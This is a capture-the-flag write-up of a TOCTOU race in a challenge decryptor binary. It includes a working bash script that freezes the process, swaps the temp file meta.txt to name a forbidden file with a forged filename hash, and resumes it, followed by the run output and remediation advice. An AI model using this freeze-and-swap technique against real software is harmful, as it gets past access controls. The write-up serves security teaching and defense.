# Race Condition — TOCTOU Temp-File Swap (`objRace`, Santa Secure Decryptor)

**Category:** Pwn / race condition (TOCTOU — time-of-check to time-of-use)
**Target:** `race.2026.holidayhackchallenge.com` (challenge `termRace`) — a `decrypt` binary ("Santa Secure Decryptor")
**Scenario:** Four encrypted files are approved for normal access; a fifth (`file5.enc`) is present but the decryptor insists it is "unknown." Find the secret word inside `file5.enc` and submit it in the game.
**Technique:** Win the race between the decryptor's *check* and its *use* of a temporary `meta.txt` file — swap its contents during the "Decrypting…" pause so the approved run decrypts the forbidden file.
**Secret word:** `snowcap`

---

## 1. Summary

The Santa Secure Decryptor will decrypt `file1.enc`–`file4.enc` but refuses `file5.enc` as "Unknown file." While it runs, it briefly writes a temporary `meta.txt` describing *what* it's about to decrypt (`file=…`, `hash=…`), pauses ("Decrypting…"), then **re-reads `meta.txt`** to perform the decryption.

That gap between writing/validating `meta.txt` and acting on it is a classic **TOCTOU race**. The validation only confirms the `hash` matches the `file=` name string — it never re-confirms that the file is one of the approved four against a trusted source. So during the pause, an attacker rewrites `meta.txt` to `file=file5.enc` with the correct hash of that filename, and the decryptor happily decrypts the "unknown" file.

The reliable, race-free version doesn't actually race: it **freezes** the process (`SIGSTOP`) the instant `meta.txt` appears, rewrites the file cleanly, then **resumes** it (`SIGCONT`). Running it produces the secret word **`snowcap`**.

---

## 2. Recon — the decryptor and its files

The environment presents the decryptor and five encrypted files; `file5.enc` is the prize:

![Santa Secure Decryptor ready; ls shows file1.enc through file5.enc](images/01-decryptor-intro.png)

Running it on an approved file prints `=== Santa Secure Decryptor ===`, then `Decrypting…`, a pause, then `Done.` Running it on `file5.enc` prints `Unknown file.` The in-game hints (and the NPC Rose Mold) all point at the pause:

- **Watch the Directory** — run it on an allowed file and watch what new files appear while it's "Decrypting…".
- **Contents Can Change** — a temp file can influence what the program does next; consider changing its contents before it finishes.
- **Programs Have Manners, Briefly** — a temp file may appear only for a moment.

![NPC hint: "It's just slow. Watch it while it's working."](images/02-hint-watch-it-working.png)

Together with the challenge slug **`objRace`** (object race), these describe a temp-file TOCTOU.

---

## 3. Understanding the binary

`strings` on the decryptor reveals exactly how it uses the temp file — the format strings it writes and the scanf formats it reads back:

![strings output of the decrypt binary showing the meta.txt format strings](images/03-strings-binary.png)

Key strings:

- Writes with `file=%s` / `hash=%s`
- Reads back with `file=%127s` / `hash=%64s` (so `hash` is 64 hex chars → **SHA-256**)
- Allow-list literals `file1.enc file2.enc file3.enc file4.enc`
- `Decrypting...`, `Done.`, `Unknown file.`, and the temp filename `meta.txt`
- Built with GCC (Debian 12.2.0) — an ordinary dynamically-linked C ELF

This confirms the flow: write `meta.txt` → pause → re-read `meta.txt` → validate `hash` against the `file=` name → decrypt. The hash is computed over the **filename string**, not the file's real identity, which is the exploitable weakness.

---

## 4. Catching the temp file

Watching the working directory during the pause (a polling loop, or `find . -name meta.txt`) catches `meta.txt` while it exists. A simple catch script confirms it appears and dumps its contents:

![find3.sh — polling loop that catches meta.txt during the pause](images/05-catch-script.png)

![Caught meta.txt for an approved run: file=file1.enc, hash=88bf5af7…](images/04-caught-meta-txt.png)

For an approved run on `file1.enc`, the captured temp file reads:

```
file=file1.enc
hash=88bf5af78765c7994e13112bb39c5dbf98c330d41c50da16cbdcbb2ec05a85f6
```

> The hash is the SHA-256 of the **filename string** (e.g. `printf '%s' 'file1.enc' | sha256sum`), not of the file's bytes — so the attacker can compute a valid hash for *any* filename, including `file5.enc`.
>
> Timing-independent alternatives to a polling loop: `gdb` with `catch syscall openat` prints the exact path, reading `/proc/<pid>/fd`, or an `LD_PRELOAD` shim hooking `open`/`openat`/`unlink`.

---

## 5. The exploit — freeze, swap, resume

The deterministic approach removes the race entirely: launch the decryptor on an **approved** file (`file2.enc`), and the moment `meta.txt` appears, send `SIGSTOP` to freeze the process mid-pause. With the process frozen there's no timing pressure — overwrite `meta.txt` to point at `file5.enc` with the hash of that filename, then `SIGCONT` to resume. The decryptor re-reads the now-swapped `meta.txt` and decrypts `file5.enc`.

```bash
#!/bin/bash
# freeze decrypt when meta.txt appears, swap its contents, then resume.

TARGET="file5.enc"                                   # the forbidden file we want decrypted
HASH=$(printf '%s' "$TARGET" | sha256sum | cut -f1 -d' ')   # SHA-256 of the FILENAME string
echo ">>> computed hash for '$TARGET': $HASH"

echo ">>> launching decrypt on file2.enc"
./decrypt file2.enc &                                # run against an APPROVED file
PID=$!

echo ">>> watching for meta.txt..."
while kill -0 "$PID" 2>/dev/null; do
  META=$(find . -name meta.txt 2>/dev/null | head -1)
  if [ -n "$META" ]; then
    kill -STOP "$PID"                                # PAUSE decrypt (no race while frozen)
    echo ">>> paused decrypt (PID $PID); found $META"
    cat "$META"                                      # original: file=file2.enc hash=...
    printf 'file=%s\nhash=%s\n' "$TARGET" "$HASH" > "$META"   # swap to file5.enc
    kill -CONT "$PID"                                # RESUME decrypt
    break
  fi
done
wait "$PID"
```

> **Key detail:** freezing first makes the write safe. If you instead overwrite a *live* (running) process's `meta.txt`, use an **atomic rename** (`printf '…' > meta.new && mv -f meta.new meta.txt`) so the decryptor can't read a half-written (torn) file and fail the hash check. Also compute the hash exactly as the program does — over the filename string, with the same trailing-newline behavior.

---

## 6. Result — the secret word

Running the freeze-swap-resume script wins cleanly. The output shows the original `meta.txt` (`file=file2.enc`), the swapped one (`file=file5.enc` with the matching hash), and the decrypted result of the forbidden file:

![Winning run: paused PID 357, swapped meta.txt to file5.enc, resumed, output "snowcap"](images/06-winning-freeze-swap-run.png)

```
>>> computed hash for 'file5.enc': e47efc406c7ccbf50ad33b10648e9bcdc526418db7226253754f760557178f1c
>>> launching decrypt on file2.enc
>>> paused decrypt (PID 357); found ./meta.txt
>>> original meta.txt:
file=file2.enc
hash=e002cb4c244f281636a647955e920a9e9c060eb5bd6e0c4da9d743899bb1d3a1
>>> new meta.txt:
file=file5.enc
hash=e47efc406c7ccbf50ad33b10648e9bcdc526418db7226253754f760557178f1c
>>> resumed decrypt
snowcap
Done.
```

**Secret word: `snowcap`** — decrypted from `file5.enc` and submitted in the game, which advances the story (Rose Mold's glyph translation is recorded in the Story tab):

![In-game confirmation: Rose Mold delivers the glyph translation for the Story tab](images/07-secret-word-accepted.png)

---

## 7. Recovered values

| Item | Value |
|---|---|
| Host | `race.2026.holidayhackchallenge.com` (challenge `termRace`) |
| Binary | `decrypt` ("Santa Secure Decryptor"), C ELF (GCC Debian 12.2.0) |
| Temp file | `meta.txt` — `file=%s` / `hash=%s` (hash = SHA-256 of the filename string) |
| Approved files | `file1.enc`–`file4.enc`; **forbidden:** `file5.enc` |
| `file1.enc` hash (approved) | `88bf5af78765c7994e13112bb39c5dbf98c330d41c50da16cbdcbb2ec05a85f6` |
| `file5.enc` filename hash (forged) | `e47efc406c7ccbf50ad33b10648e9bcdc526418db7226253754f760557178f1c` |
| Exploit | launch on `file2.enc` → `SIGSTOP` on `meta.txt` → rewrite to `file5.enc` → `SIGCONT` |
| Secret word | `snowcap` |

---

## 8. Key takeaways & remediation

- **TOCTOU: validate and use atomically.** The bug is the window between writing/validating `meta.txt` and re-reading it to act. The program should hold the decryption target in memory after validation rather than re-reading a world-writable temp file.
- **A filename hash proves nothing about authorization.** Validating `SHA-256(filename)` only proves the attacker can spell a filename — it's trivially forgeable for `file5.enc`. Bind access decisions to a trusted source (an allow-list checked at use time, file identity/inode, or a signature over the file's actual bytes).
- **Don't stage security-relevant state in predictable, writable temp files.** Use `O_TMPFILE`/anonymous files, a private per-process directory with safe permissions, or keep the metadata in process memory so no other process can touch it.
- **`SIGSTOP` turns a race into a certainty.** Any "race" that a user can freeze with a signal isn't really a race — the defense can't rely on the window being too small. Remove the recheck, not just shorten it.
- **Least privilege on the directory.** The decryptor's working directory was writable by the attacker's shell; isolating it (or running the decryptor under a different user) would have blocked the swap.


